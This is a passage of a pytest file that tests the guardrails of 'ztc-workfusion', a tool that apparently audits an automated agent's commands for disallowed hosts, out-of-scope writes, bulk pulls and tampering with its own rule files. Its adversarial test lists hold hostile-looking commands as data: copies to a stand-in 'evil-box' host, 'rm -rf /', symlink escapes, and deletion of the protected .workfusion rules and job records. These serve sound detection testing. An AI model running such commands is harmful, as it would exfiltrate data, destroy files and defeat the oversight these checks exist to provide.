"""Synthetic unit and CLI tests for ztc-workfusion v1.6.1 false-positive fixes,
number_source cap (200), and `ztc-wf reverify`.

All fixtures, paths, host aliases, and filenames in this module are 100% synthetic.
"""
from __future__ import annotations

import io
import json
import tarfile
from pathlib import Path
from typing import Any

import pytest

import ztc_workfusion
from ztc_workfusion import cli
from ztc_workfusion.config import WorkfusionConfig
from ztc_workfusion.guardrails import evaluate_guardrails
from ztc_workfusion.job_manager import JobManager
from ztc_workfusion.number_source import MAX_SOURCE_NUMBERS, recheck_numbers_on_source
from ztc_workfusion.verify import Evidence, scope_flag_details, verify_report


def _codes(details: list[dict[str, str]]) -> list[str]:
    return [d["code"] for d in details]


def _make_ev(
    *,
    commands: list[str] | None = None,
    writes: list[str] | None = None,
    scripts: dict[str, str] | None = None,
    local_scripts: set[str] | None = None,
    remote_scripts: set[str] | None = None,
    remote_script_cmds: dict[str, list[str]] | None = None,
) -> Evidence:
    return Evidence(
        commands=list(commands or []),
        writes=list(writes or []),
        scripts=dict(scripts or {}),
        local_scripts=set(local_scripts or ()),
        remote_scripts=set(remote_scripts or ()),
        remote_script_cmds=dict(remote_script_cmds or {}),
    )


# ---------------------------------------------------------------------------
# 1. Host Attribution (`ssh_host_disallowed`) — FPs cleared + TPs preserved
# ---------------------------------------------------------------------------


class TestHostAttributionV161:
    def test_local_drive_letters_urls_grep_comments_wrappers_not_remote(self) -> None:
        ev = _make_ev(commands=[
            "python -m py_compile D:/ws/code/eval_mod.py D:/ws/code/helper.py",
            "foreach ($f in @('D:\\ws\\docs\\a.md', 'D:\\ws\\docs\\b.md')) { Get-FileHash $f -Algorithm MD5 }",
            "python -c \"import hashlib, pathlib; p = pathlib.Path('D:/ws/code/x.py'); print(hashlib.md5(p.read_bytes()).hexdigest())\"",
            "Write-Output 'https://example.org/repo:main  file.py:42: match  key: value'",
            "Get-ChildItem env:PATH; Test-Path HKLM:\\Software",
            "# scp other-box:/srv/file.txt .",
            "Get-Command ssh, scp; where.exe ssh",
            "python D:/ws/tools/remote_helper.py -Tool scp -Mode check",
            "@'\nssh evil-box 'rm -rf /'\n'@ | Out-Null",
        ])
        details = scope_flag_details(
            ev, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=["gpu-box"], write_scope=["D:/ws/code/eval_mod.py"], workspace_dir="D:/ws",
        )
        assert "ssh_host_disallowed" not in _codes(details)

    def test_truncated_512_char_command_ending_at_ssh_not_false_positive(self) -> None:
        prefix = "python -c \"print('" + ("a" * 470) + "')\"; scp -o BatchMode=yes "
        cmd = prefix + "\u2026"
        assert len(cmd) >= 480
        ev = _make_ev(commands=[cmd])
        details = scope_flag_details(
            ev, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=["gpu-box"], write_scope=["D:/ws/exp"], workspace_dir="D:/ws",
        )
        assert "ssh_host_disallowed" not in _codes(details)

    @pytest.mark.parametrize("bad_cmd", [
        "ssh other-box 'ls /tmp'",
        "ssh -o HostName=evil-box gpu-box 'ls'",
        "ssh -J jump-evil gpu-box 'ls'",
        "ssh -o ProxyJump=jump-evil gpu-box 'ls'",
        "ssh gpu-box 'ssh evil-box ls'",
        "scp D:/ws/exp/a.txt scp://evil-box/tmp/a.txt",
        "rsync -av D:/ws/exp/a.txt rsync://evil-box/mod/",
        "rsync -av D:/ws/exp/a.txt evil-box::mod/",
        "Invoke-Command -ComputerName evil-box -ScriptBlock { Get-Date }",
        "python -c \"import os; os.system('ssh evil-box ls')\"",
    ])
    def test_adversarial_disallowed_hosts_still_flagged(self, bad_cmd: str) -> None:
        ev = _make_ev(commands=[bad_cmd])
        details = scope_flag_details(
            ev, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=["gpu-box"], write_scope=["D:/ws/exp", "gpu-box:/srv/exp"], workspace_dir="D:/ws",
        )
        assert "ssh_host_disallowed" in _codes(details), f"Missed disallowed host in: {bad_cmd}"

    def test_local_only_job_flags_truncated_ssh_and_diverged_prefix(self) -> None:
        # Local-only job (ssh_hosts=[]): even truncated ssh must flag
        pad = "echo " + ("x" * 470) + "; ssh -o BatchMode=yes \u2026"
        ev1 = _make_ev(commands=[pad])
        d1 = scope_flag_details(
            ev1, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=[], write_scope=["D:/ws/exp"], workspace_dir="D:/ws",
        )
        assert "ssh_host_disallowed" in _codes(d1)

        # Allowed=['gpu-box'] but truncated prefix already diverged ('ev…')
        pad2 = "echo " + ("x" * 470) + "; ssh ev\u2026"
        ev2 = _make_ev(commands=[pad2])
        d2 = scope_flag_details(
            ev2, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=["gpu-box"], write_scope=["D:/ws/exp"], workspace_dir="D:/ws",
        )
        assert "ssh_host_disallowed" in _codes(d2)


# ---------------------------------------------------------------------------
# 2. Write Scope (`write_outside_scope`) — FPs cleared + TPs preserved
# ---------------------------------------------------------------------------


class TestWriteScopeV161:
    def test_pure_readers_pycache_and_single_kill_not_writes(self) -> None:
        ev = _make_ev(commands=[
            "python -m py_compile D:/ws/code/other.py",
            "python -c \"import hashlib, pathlib; b = pathlib.Path('D:/ws/code/other.py').read_bytes(); print(hashlib.md5(b).hexdigest())\"",
            "cat D:/ws/code/other.py; head -n 5 D:/ws/code/other.py; grep foo D:/ws/code/other.py",
            "Get-Content D:/ws/code/other.py; Get-FileHash D:/ws/code/other.py; Test-Path D:/ws/code/other.py",
            "rm -rf D:/ws/code/__pycache__",
            "ssh gpu-box 'OLD=$(pgrep -f worker_job); kill $OLD; ps -ef | grep worker'",
        ])
        details = scope_flag_details(
            ev, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=["gpu-box"], write_scope=["D:/ws/exp", "gpu-box:/srv/exp"], workspace_dir="D:/ws",
        )
        assert "write_outside_scope" not in _codes(details)
        assert "blanket_kill" not in _codes(details)

    def test_heredocs_multiline_python_c_and_ps_herestring_no_bogus_writes(self) -> None:
        script_body = """#!/usr/bin/env bash
set -euo pipefail
PY=/opt/venv/bin/python
ROOT=/srv/exp
cd "$ROOT"
$PY - <<'EOF'
score = 0.95
cp = score >= 0.01
print("file.py:12: [0] > 80")
EOF
$PY -c "
vals = [0.1, 0.9]
ok = vals[1] >= 0.5
print('ok=', ok)
"
cat <<'MDEOF' > "$ROOT/summary.md"
| metric | > 80 | >= 90 |
MDEOF
"""
        trunc_py_ssh = (
            "ssh -o BatchMode=yes gpu-box 'date; /opt/venv/bin/python -c \"\n"
            "import json\n"
            + ("x = 1\n" * 65)
            + "if score >= 0.5:\n"
            "    rm = run_model(a, b)\n"
            "print(rm)\u2026"
        )
        ps_hs = (
            "$txt = @'\n"
            "if val >= 10: <entry> > /srv/outside/nope.txt\n"
            "'@\n"
            "Set-Content -Path D:/ws/exp/note.txt -Value $txt"
        )
        ev = _make_ev(
            commands=[trunc_py_ssh, ps_hs],
            scripts={"D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts/check.sh": script_body},
            remote_scripts={"D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts/check.sh"},
            remote_script_cmds={
                "D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts/check.sh": [
                    "ssh gpu-box 'bash /tmp/wf_wf_20261215_010000_aa11bb_check.sh'"
                ]
            },
        )
        details = scope_flag_details(
            ev, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=["gpu-box"], write_scope=["D:/ws/exp", "gpu-box:/srv/exp"], workspace_dir="D:/ws",
        )
        assert "write_outside_scope" not in _codes(details), details

    def test_always_allowed_targets_and_artifact_tmp_staging(self, tmp_path: Path) -> None:
        ws = tmp_path / "ws"
        ws.mkdir()
        jid = "wf_20261215_010000_aa11bb"
        art = ws / ".workfusion" / "jobs" / jid / "artifacts"
        art.mkdir(parents=True)
        ev = _make_ev(
            commands=[
                f"scp {art.as_posix()}/job_spec.json gpu-box:/tmp/",
                "ssh gpu-box 'sed -i \"s/\\r$//\" /tmp/job_spec.json; mv /tmp/job_spec.json /tmp/wf_wf_20261215_010000_aa11bb_spec.json'",
                f"ssh gpu-box 'rm -f /tmp/wf_{jid}_check*.py /tmp/wf_scratch_item.txt'",
                f"Set-Content -Path {(ws / '.workfusion' / 'notes.md').as_posix()} -Value ok",
            ],
            writes=[
                str(art / "job_spec.json"),
                str(ws / ".workfusion" / "jobs" / jid / "notes_extra.txt"),
            ],
        )
        details = scope_flag_details(
            ev, read_only=False, job_id=jid, artifacts=str(art),
            ssh_hosts=["gpu-box"],
            write_scope=[f"{ws.as_posix()}/exp", "gpu-box:/srv/exp"],
            workspace_dir=str(ws),
        )
        assert "write_outside_scope" not in _codes(details), details

    def test_dir_target_scp_glob_subset_atomic_new_and_file_lease_mkdir_p(self) -> None:
        jid = "wf_20261215_010000_aa11bb"
        art = f"D:/ws/.workfusion/jobs/{jid}/artifacts"
        py_script = (
            "from pathlib import Path\n"
            "OUT_DIR = Path('D:/ws/reports')\n"
            "OUT_DIR.mkdir(parents=True, exist_ok=True)\n"
            "s = 'a\\\\b'.replace('\\\\', '/')\n"
            "(OUT_DIR / 'rep_v1.json').write_text(s)\n"
        )
        ev = _make_ev(
            commands=[
                "scp D:/ws/code/mod_a.py gpu-box:/srv/code/",
                "scp D:/ws/code/mod_*.py gpu-box:/srv/code/",
                "$files = @('code/mod_a.py', 'code/mod_b.py'); $srv = '/srv'; foreach ($f in $files) { scp $f \"gpu-box:$srv/$f.new\" }",
                "ssh gpu-box 'mkdir -p /srv/reports && mv /srv/code/mod_a.py.new /srv/code/mod_a.py'",
                "New-Item -ItemType Directory -Force -Path D:/ws/reports | Out-Null",
                "New-Item -ItemType Directory -Force -Path D:/ws/exp/a, D:/ws/exp/b | Out-Null",
                "Remove-Item -Force -ErrorAction SilentlyContinue D:/ws/exp/tmp.txt",
                "git -C D:/ws apply --check D:/ws/exp/fix.diff",
            ],
            scripts={f"{art}/build.py": py_script},
            local_scripts={f"{art}/build.py"},
        )
        details = scope_flag_details(
            ev, read_only=False, job_id=jid, artifacts=art,
            ssh_hosts=["gpu-box"],
            write_scope=[
                "D:/ws/exp",
                "D:/ws/code/mod_*",
                "gpu-box:/srv/code/mod_*",
                "D:/ws/reports/rep_v1*",
                "gpu-box:/srv/reports/rep_v1.json",
            ],
            workspace_dir="D:/ws",
        )
        assert "write_outside_scope" not in _codes(details), details

    def test_tar_extract_inspects_members_in_scope_and_flags_out_of_scope(self, tmp_path: Path) -> None:
        ws = tmp_path / "ws"
        jid = "wf_20261215_010000_aa11bb"
        art = ws / ".workfusion" / "jobs" / jid / "artifacts"
        art.mkdir(parents=True)

        good_tar = art / "good.tar.gz"
        with tarfile.open(good_tar, "w:gz") as tf:
            info = tarfile.TarInfo("exp/out.json")
            raw = b"{}"
            info.size = len(raw)
            tf.addfile(info, io.BytesIO(raw))

        bad_tar = art / "bad.tar.gz"
        with tarfile.open(bad_tar, "w:gz") as tf:
            info = tarfile.TarInfo("code/outside.py")
            raw = b"x = 1\n"
            info.size = len(raw)
            tf.addfile(info, io.BytesIO(raw))

        ev_good = _make_ev(commands=[f"tar -xzf {good_tar.as_posix()} -C {ws.as_posix()}"])
        d_good = scope_flag_details(
            ev_good, read_only=False, job_id=jid, artifacts=str(art),
            ssh_hosts=[], write_scope=[f"{ws.as_posix()}/exp"], workspace_dir=str(ws),
        )
        assert "write_outside_scope" not in _codes(d_good), d_good

        ev_bad = _make_ev(commands=[f"tar -xzf {bad_tar.as_posix()} -C {ws.as_posix()}"])
        d_bad = scope_flag_details(
            ev_bad, read_only=False, job_id=jid, artifacts=str(art),
            ssh_hosts=[], write_scope=[f"{ws.as_posix()}/exp"], workspace_dir=str(ws),
        )
        assert "write_outside_scope" in _codes(d_bad)

    def test_true_positive_new_item_and_copy_item_outside_dir_lease_still_flagged(self) -> None:
        # Exact brief true positive: New-Item creating parent dir outside a narrower directory lease
        ev = _make_ev(commands=[
            "New-Item -ItemType Directory -Force -Path 'D:/scratch_area' | Out-Null\n"
            "Copy-Item -Recurse -Force 'D:/ws/draft' 'D:/scratch_area/sub_only'",
        ])
        details = scope_flag_details(
            ev, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=[],
            write_scope=["D:/ws/bank", "D:/scratch_area/sub_only"],
            workspace_dir="D:/ws",
        )
        assert "write_outside_scope" in _codes(details)

    @pytest.mark.parametrize("bad_cmd", [
        # Protected .workfusion files
        "Set-Content -Path D:/ws/.workfusion/rules.json -Value '{}'",
        "Set-Content -Path D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/spec.json -Value '{}'",
        "Set-Content -Path D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/stream.ndjson -Value ''",
        "Set-Content -Path D:/ws/.workfusion/jobs/wf_20261201_000000_999999/artifacts/x.txt -Value x",
        # Remote /tmp abuses
        "ssh gpu-box 'rm -rf /tmp/wf_*'",
        "ssh gpu-box 'rm -rf /tmp/custom_dbg_*'",
        "ssh gpu-box 'echo bad > /tmp/wf_20261201_000000_999999_x.txt'",
        "ssh gpu-box 'echo bad > /tmp/wf_wf_20261215_010000_aa11bb/../../srv/outside.txt'",
        "ssh gpu-box 'echo bad > /tmp/unnamespaced.md'",
        # Symlink / junction escapes
        "ssh gpu-box 'ln -s /srv/outside /tmp/wf_wf_20261215_010000_aa11bb_lnk'",
        "New-Item -ItemType SymbolicLink -Path D:/ws/exp/lnk -Target D:/ws/outside.txt",
        # .new on directory lease & recursive rm on .new beside an exact file lease
        "touch D:/ws/exp.new",
        "ssh gpu-box 'rm -rf /srv/code/exact_file.py.new'",
        # Non-subset glob scp
        "scp D:/ws/code/*.py gpu-box:/srv/code/",
        # Truncated path already diverged outside scope
        "echo " + ("a" * 440) + "; scp D:/ws/exp/a.py gpu-box:/srv/other/x\u2026",
        # Python os.replace outside lease & 1-arg Path.replace outside lease
        "python -c \"import os; os.replace('D:/ws/exp/a.txt', 'D:/ws/outside.txt')\"",
        "python -c \"from pathlib import Path; Path('D:/ws/exp/a.txt').replace('D:/ws/outside.txt')\"",
        # Unquoted heredoc command substitution write outside lease
        "ssh gpu-box 'cat <<EOF > /srv/exp/a.txt\n$(touch /srv/outside.txt)\nEOF'",
    ])
    def test_adversarial_out_of_lease_writes_always_flagged(self, bad_cmd: str) -> None:
        jid = "wf_20261215_010000_aa11bb"
        ev = _make_ev(commands=[bad_cmd])
        details = scope_flag_details(
            ev, read_only=False, job_id=jid,
            artifacts=f"D:/ws/.workfusion/jobs/{jid}/artifacts",
            ssh_hosts=["gpu-box"],
            write_scope=["D:/ws/exp", "gpu-box:/srv/exp", "gpu-box:/srv/code/mod_*", "gpu-box:/srv/code/exact_file.py"],
            workspace_dir="D:/ws",
        )
        assert "write_outside_scope" in _codes(details), f"Missed out-of-lease write: {bad_cmd}"


# ---------------------------------------------------------------------------
# 3. Bulk Pull (`bulk_pull_ext` & `bulk_pull_size`) — FPs cleared + TPs kept
# ---------------------------------------------------------------------------


class TestBulkPullV161:
    def _write_rules(self, tmp_path: Path, payload: dict[str, Any]) -> Path:
        p = tmp_path / "rules.json"
        p.write_text(json.dumps(payload), encoding="utf-8")
        return p

    def test_non_pull_truncated_push_text_pulls_braces_ps_loop_and_5mb_json(self, tmp_path: Path) -> None:
        # Default 50 MB max_bytes (no explicit max_bytes in rules.json)
        rules_p = self._write_rules(
            tmp_path,
            {"no_bulk_pull": {"allowed_ext": [".log", ".json", ".txt", ".md", ".csv", ".py", ".sh"]}},
        )
        big_json = tmp_path / "readout_big.json"
        big_json.write_bytes(b"{" + b" " * 5_450_000 + b"}")  # ~5.45 MB < 50 MB default

        trunc_push = "echo " + ("x" * 440) + "; scp D:/ws/code/a.py gpu-box:/srv/code/a.py.new \u2026"
        flags, _ = evaluate_guardrails(
            configured_rules_file=rules_p,
            workspace_dir=str(tmp_path),
            commands=[
                "python -c \"import hashlib, pathlib; print(hashlib.md5(pathlib.Path('D:/ws/code/a.py').read_bytes()).hexdigest())\"",
                trunc_push,
                f"scp gpu-box:/tmp/fix.diff {tmp_path.as_posix()}/fix.diff",
                f"scp gpu-box:/tmp/fix.patch {tmp_path.as_posix()}/fix.patch",
                f"scp gpu-box:/tmp/done.sentinel {tmp_path.as_posix()}/done.sentinel",
                f"scp gpu-box:/tmp/fig.pdf {tmp_path.as_posix()}/fig.pdf",
                f"scp gpu-box:/tmp/MD5SUMS {tmp_path.as_posix()}/MD5SUMS",
                f"scp gpu-box:/srv/out/{{a.json,b.json}} {tmp_path.as_posix()}/",
                f"$dir = '/srv/out'; foreach ($f in @('x.json', 'y.json')) {{ scp \"gpu-box:$dir/$f\" {tmp_path.as_posix()}/ }}",
                f"scp gpu-box:/srv/out/readout_big.json {big_json.as_posix()}",
            ],
            tool_paths=[], writes=[], scripts={},
            local_script_lines=[], remote_scripts={}, remote_script_cmds={}, brief_text="",
        )
        assert not flags, f"Unexpected bulk_pull flags: {flags}"

    @pytest.mark.parametrize("pull_cmd", [
        "scp gpu-box:/srv/weights/best.pt D:/ws/exp/",
        "scp gpu-box:/srv/figs/plot.png D:/ws/exp/",
        "scp gpu-box:/srv/out/archive.tar.gz D:/ws/exp/",
        "scp gpu-box:/srv/ckpt/model.ckpt-1000.data-00000-of-00001 D:/ws/exp/",
        "ssh gpu-box 'cat /srv/weights/best.pt' > D:/ws/exp/out.log",
        "ssh gpu-box 'tar cf - /srv/data' | tar xf - -C D:/ws/exp",
    ])
    def test_real_weight_media_archive_pulls_still_flagged(self, tmp_path: Path, pull_cmd: str) -> None:
        rules_p = self._write_rules(
            tmp_path,
            {"no_bulk_pull": {"allowed_ext": [".log", ".json", ".txt", ".md", ".csv", ".py", ".sh"]}},
        )
        flags, _ = evaluate_guardrails(
            configured_rules_file=rules_p,
            workspace_dir=str(tmp_path),
            commands=[pull_cmd],
            tool_paths=[], writes=[], scripts={},
            local_script_lines=[], remote_scripts={}, remote_script_cmds={}, brief_text="",
        )
        assert any("bulk pull" in f.lower() for f in flags), f"Missed real bulk pull: {pull_cmd}"

    def test_opaque_dir_pull_magic_bytes_and_size_cap_flagged(self, tmp_path: Path) -> None:
        rules_p = self._write_rules(tmp_path, {"no_bulk_pull": {"max_bytes": 1000}})
        landed = tmp_path / "pulled_dir"
        landed.mkdir()
        # Disguised PNG magic bytes inside an unknown/generic file
        (landed / "blob.bin").write_bytes(b"\x89PNG\r\n\x1a\n" + b"\x00" * 32)
        flags, _ = evaluate_guardrails(
            configured_rules_file=rules_p,
            workspace_dir=str(tmp_path),
            commands=[f"scp -r gpu-box:/srv/out/ {landed.as_posix()}"],
            tool_paths=[], writes=[], scripts={},
            local_script_lines=[], remote_scripts={}, remote_script_cmds={}, brief_text="",
        )
        assert any("disallowed extension" in f for f in flags), flags

        # Oversized allowed text pull over configured max_bytes (1000 B)
        big_txt = tmp_path / "big.json"
        big_txt.write_text("{" + " " * 1500 + "}", encoding="utf-8")
        flags2, _ = evaluate_guardrails(
            configured_rules_file=rules_p,
            workspace_dir=str(tmp_path),
            commands=[f"scp gpu-box:/srv/out/big.json {big_txt.as_posix()}"],
            tool_paths=[], writes=[], scripts={},
            local_script_lines=[], remote_scripts={}, remote_script_cmds={}, brief_text="",
        )
        assert any("exceeds max_bytes" in f for f in flags2), flags2


# ---------------------------------------------------------------------------
# 4. `number_source` Cap 200 + Single Summary Info Flag
# ---------------------------------------------------------------------------


def test_number_source_cap_200_single_summary_flag(tmp_path: Path) -> None:
    assert MAX_SOURCE_NUMBERS == 200
    src = tmp_path / "metrics.json"
    payload = {f"m{i}": i for i in range(205)}
    src.write_text(json.dumps(payload), encoding="utf-8")
    numbers = [
        {"name": f"m{i}", "value": str(i), "source": f"{src.as_posix()} m{i}",
         "source_file": str(src), "json_key": f"m{i}"}
        for i in range(205)
    ]
    records, summary, flags = recheck_numbers_on_source(
        numbers, ssh_hosts=[], remote=False, local_allowed_roots=[str(tmp_path)],
    )
    assert len(records) == 205
    assert sum(1 for r in records if r["status"] == "verified_on_source") == 200
    over = [r for r in records if r.get("over_cap")]
    assert len(over) == 5
    assert all(r["status"] == "not_checked" for r in over)
    assert len(flags) == 1
    assert flags[0] == ("number_source_unreadable", "5 numbers beyond the per-job cap (200) were not source-checked")
    assert "200 verified" in summary and "5 not checked" in summary


# ---------------------------------------------------------------------------
# 5. `ztc-wf reverify` API & CLI
# ---------------------------------------------------------------------------


def _seed_job(
    ws: Path,
    jid: str,
    *,
    status: str = "SUCCESS",
    finished_at: float = 1796500000.0,  # 2026-12-05T...
    commands: list[str] | None = None,
    prev_ver: dict[str, Any] | None = None,
    write_scope: list[str] | None = None,
    ssh_hosts: list[str] | None = None,
    report: dict[str, Any] | None = None,
    omit_full_result: bool = False,
) -> Path:
    jdir = ws / ".workfusion" / "jobs" / jid
    (jdir / "artifacts").mkdir(parents=True, exist_ok=True)
    spec = {
        "job_id": jid,
        "title": f"Synthetic {jid}",
        "workspace_dir": str(ws),
        "read_only": False,
        "ssh_hosts": list(ssh_hosts if ssh_hosts is not None else ["gpu-box"]),
        "write_scope": list(write_scope if write_scope is not None else [f"{ws.as_posix()}/exp", "gpu-box:/srv/exp"]),
        "created_at": finished_at - 60.0,
    }
    (jdir / "spec.json").write_text(json.dumps(spec), encoding="utf-8")
    st = {
        "job_id": jid,
        "title": f"Synthetic {jid}",
        "status": status,
        "attempt": 1,
        "created_at": finished_at - 60.0,
        "finished_at": finished_at if status in ("SUCCESS", "FAILED", "CANCELLED") else None,
        "brief": "old brief",
    }
    (jdir / "status.json").write_text(json.dumps(st), encoding="utf-8")
    stream_lines = []
    for i, cmd in enumerate(commands or [], 1):
        stream_lines.append(json.dumps({
            "event": "step_update",
            "step_update": {
                "step_index": i,
                "state": "DONE",
                "step_type": "tool",
                "tool_name": "run_command",
                "tool_info": {"name": "run_command", "parameters": {"CommandLine": cmd}},
            },
        }))
    (jdir / "stream.ndjson").write_text("\n".join(stream_lines) + ("\n" if stream_lines else ""), encoding="utf-8")
    if not omit_full_result:
        rep = report if report is not None else {
            "outcome": "success",
            "summary": "Synthetic job done.",
            "changes": [{"host": "local", "path": f"{ws.as_posix()}/exp/moved_later.txt", "what": "created"}],
            "numbers": [],
            "checks": [],
        }
        fr = {"job_id": jid, "attempt": 1, "report": rep, "verification": prev_ver}
        (jdir / "full_result.json").write_text(json.dumps(fr), encoding="utf-8")
    return jdir


class TestReverifyCLIAndAPI:
    def _make_manager(self, tmp_path: Path) -> JobManager:
        cfg = WorkfusionConfig(state_dir=tmp_path / "state")
        return JobManager(cfg)

    def test_reverify_clears_fp_keeps_history_skips_active_and_missing_and_is_idempotent(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        ws = tmp_path / "ws"
        ws.mkdir()
        (ws / ".workfusion").mkdir()
        (ws / ".workfusion" / "rules.json").write_text(
            json.dumps({"no_bulk_pull": {"allowed_ext": [".json", ".md", ".txt", ".log"]}}), encoding="utf-8"
        )

        # Job 1: ended job with old FP ssh_host_disallowed + old exceeds-max-40 noise + real remote server_job_log_missing
        # Notice `exp/moved_later.txt` does NOT exist on disk anymore, simulating post-job workspace refactor!
        old_ver = {
            "ok": False,
            "flags": [
                "remote command to a host outside ['gpu-box'] (1x), e.g.: python -m py_compile D:/ws/a.py",
                "log of server job gq_1 not found: /srv/logs/gq_1.log",
                "number source unreadable m41: exceeds max 40",
                "number source unreadable m42: exceeds max 40",
            ],
            "flag_details": [
                {"code": "ssh_host_disallowed", "severity": "blocking",
                 "text": "remote command to a host outside ['gpu-box'] (1x), e.g.: python -m py_compile D:/ws/a.py"},
                {"code": "server_job_log_missing", "severity": "blocking",
                 "text": "log of server job gq_1 not found: /srv/logs/gq_1.log"},
                {"code": "number_source_unreadable", "severity": "info",
                 "text": "number source unreadable m41: exceeds max 40"},
                {"code": "number_source_unreadable", "severity": "info",
                 "text": "number source unreadable m42: exceeds max 40"},
            ],
            "flags_blocking": 2,
            "flags_info": 2,
            "checked": {"changes": "1/1 present with matching md5", "server_jobs": "0/1 queue records / logs consistent"},
            "changes_md5": [{"host": "local", "path": f"{ws.as_posix()}/exp/moved_later.txt", "status": "match", "actual_md5": "d41d8cd98f00b204e9800998ecf8427e"}],
        }
        j1_dir = _seed_job(
            ws, "wf_20261210_120000_111111",
            commands=["python -m py_compile D:/ws/code/a.py"],
            prev_ver=old_ver,
        )
        # Job 2: RUNNING active job — must NEVER be touched
        j2_dir = _seed_job(ws, "wf_20261210_120500_222222", status="RUNNING")
        # Job 3: PARKED active job — must NEVER be touched
        j3_dir = _seed_job(ws, "wf_20261210_120600_333333", status="PARKED")
        # Job 4: QUEUED active job — must NEVER be touched
        j4_dir = _seed_job(ws, "wf_20261210_120700_444444", status="QUEUED")
        # Job 5: Ended job missing full_result.json — must be skipped with reason
        _seed_job(ws, "wf_20261210_120800_555555", status="SUCCESS", omit_full_result=True)

        mgr = self._make_manager(tmp_path)

        # 1) --dry-run must NOT modify any file
        before_fr = (j1_dir / "full_result.json").read_text(encoding="utf-8")
        before_st = (j1_dir / "status.json").read_text(encoding="utf-8")
        dry = mgr.reverify_jobs(since="2026-12-01", workspace_dir=ws, dry_run=True)
        assert dry["dry_run"] is True
        assert dry["jobs_reverified"] == 1
        assert dry["jobs_written"] == 0
        assert dry["jobs_skipped"] == 4
        assert (j1_dir / "full_result.json").read_text(encoding="utf-8") == before_fr
        assert (j1_dir / "status.json").read_text(encoding="utf-8") == before_st

        # Check active and missing skip reasons
        skip_map = {s["job_id"]: s["reason"] for s in dry["skipped"]}
        assert "active job" in skip_map["wf_20261210_120500_222222"]
        assert "active job" in skip_map["wf_20261210_120600_333333"]
        assert "active job" in skip_map["wf_20261210_120700_444444"]
        assert "missing full_result.json" in skip_map["wf_20261210_120800_555555"]

        # 2) Real run updates verification, preserves history, clears FP & cap noise, keeps remote probe & zero drift
        res = mgr.reverify_jobs(since="2026-12-01", workspace_dir=ws, dry_run=False)
        assert res["jobs_reverified"] == 1
        assert res["jobs_written"] == 1
        assert res["jobs_changed"] == 1

        fr_after = json.loads((j1_dir / "full_result.json").read_text(encoding="utf-8"))
        st_after = json.loads((j1_dir / "status.json").read_text(encoding="utf-8"))
        ver_after = fr_after["verification"]
        after_codes = [d["code"] for d in ver_after["flag_details"]]

        # Old ssh FP and old exceeds-max-40 noise cleared; remote probe preserved; NO spurious change_missing!
        assert "ssh_host_disallowed" not in after_codes
        assert "number_source_unreadable" not in after_codes
        assert "change_missing" not in after_codes
        assert "server_job_log_missing" in after_codes
        assert ver_after["tool_version"] == ztc_workfusion.__version__
        assert ver_after["reverify_mode"] == "offline"
        assert "verification_history" in fr_after and len(fr_after["verification_history"]) == 1
        assert fr_after["verification_history"][0]["archived_at"]
        assert fr_after["verification_history"][0]["verification"]["flags_blocking"] == 2
        assert st_after["brief"] != "old brief"

        # Active jobs remained completely untouched
        for adir in (j2_dir, j3_dir, j4_dir):
            afr = json.loads((adir / "full_result.json").read_text(encoding="utf-8"))
            assert "verification_history" not in afr

        # 3) Second run is idempotent (no duplicate history entry)
        res2 = mgr.reverify_jobs(since="2026-12-01", workspace_dir=ws, dry_run=False)
        assert res2["jobs_changed"] == 0
        assert res2["jobs_written"] == 0
        fr_after2 = json.loads((j1_dir / "full_result.json").read_text(encoding="utf-8"))
        assert len(fr_after2["verification_history"]) == 1

        # 4) CLI `--codes` filter & unknown code exits with code 2
        monkeypatch.setenv("ZTC_WF_STATE_DIR", str(tmp_path / "state"))
        rc_ok = cli.main(["reverify", "--since", "2026-12-01", "--workspace", str(ws),
                          "--codes", "server_job_log_missing", "--dry-run"])
        assert rc_ok == 0
        out_txt = capsys.readouterr().out
        assert "reverify" in out_txt.lower()

        rc_bad = cli.main(["reverify", "--since", "2026-12-01", "--workspace", str(ws),
                           "--codes", "not_a_real_code", "--dry-run"])
        assert rc_bad == 2


# ---------------------------------------------------------------------------
# 6. Opus 5.5 Code Review Hardening Regression Tests
# ---------------------------------------------------------------------------


class TestCodeReviewHardeningV161:
    @pytest.mark.parametrize("bad_cmd", [
        # Finding 1 & 19: .workfusion parent/root/job-dir/wildcard/Windows-name bypasses
        "rm -rf D:/ws/.workfusion",
        "rm -rf D:/ws/.workfusion/jobs",
        "Remove-Item -Recurse -Force D:/ws/.workfusion/*",
        "rm -f D:/ws/.workfusion/rules*",
        "rm -rf D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb",
        "rm -f D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/*",
        "mv D:/ws/.workfusion D:/ws/exp/moved_wf",
        "Set-Content -Path D:/ws/.workfusion/rules.json. -Value '{}'",
        "Set-Content -Path D:/ws/.workfusion/rules.json:stream -Value '{}'",
        # Finding 2: $HOME expansion, tar without -C/cwd, local glob+..
        "ssh gpu-box 'cp /srv/exp/a.txt $HOME/leaked.txt'",
        "ssh gpu-box 'tar -xzf /tmp/wf_wf_20261215_010000_aa11bb_a.tar.gz'",
